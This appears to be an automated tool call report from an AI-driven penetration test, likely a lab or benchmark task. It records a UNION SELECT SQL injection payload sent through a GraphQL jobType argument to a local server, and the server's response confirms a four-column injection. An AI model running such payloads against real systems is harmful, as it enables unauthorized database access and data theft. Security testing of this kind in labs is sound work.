# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: union_col4_probe
- **Call ID**: 3IiZwbF6nyED9I3wigvNSOcdAlq

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"{ jobs(jobType: \"normal'' UNION SELECT 1,2,3,4-- \") { id type } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "no"
timeout: 15
url: http://127.0.0.1:32809/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32809/graphql/)
[info] request packet (309 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 78

{"query":"{ jobs(jobType: \"normal' UNION SELECT 1,2,3,4-- \") { id type } }"}
[info] remote 127.0.0.1:32809 is open
[info] dns: 155ns, connect: 177.458µs, server: 4.673226ms, total: 5.086617ms
[info] response: HTTP/1.1 200 OK (body size: 44)
[info] response packet [size:169] saved to /home/djx/yakit-projects/temp/http-response-3332147563.txt
[info] response packet (169 bytes):
HTTP/1.1 200 OK
date: Thu, 03 Dec 2026 07:59:48 GMT
server: uvicorn
content-type: application/json
Content-Length: 44

{"data": {"jobs": [{"id": 1, "type": "3"}]}}
``````````

## STDERR

(empty)
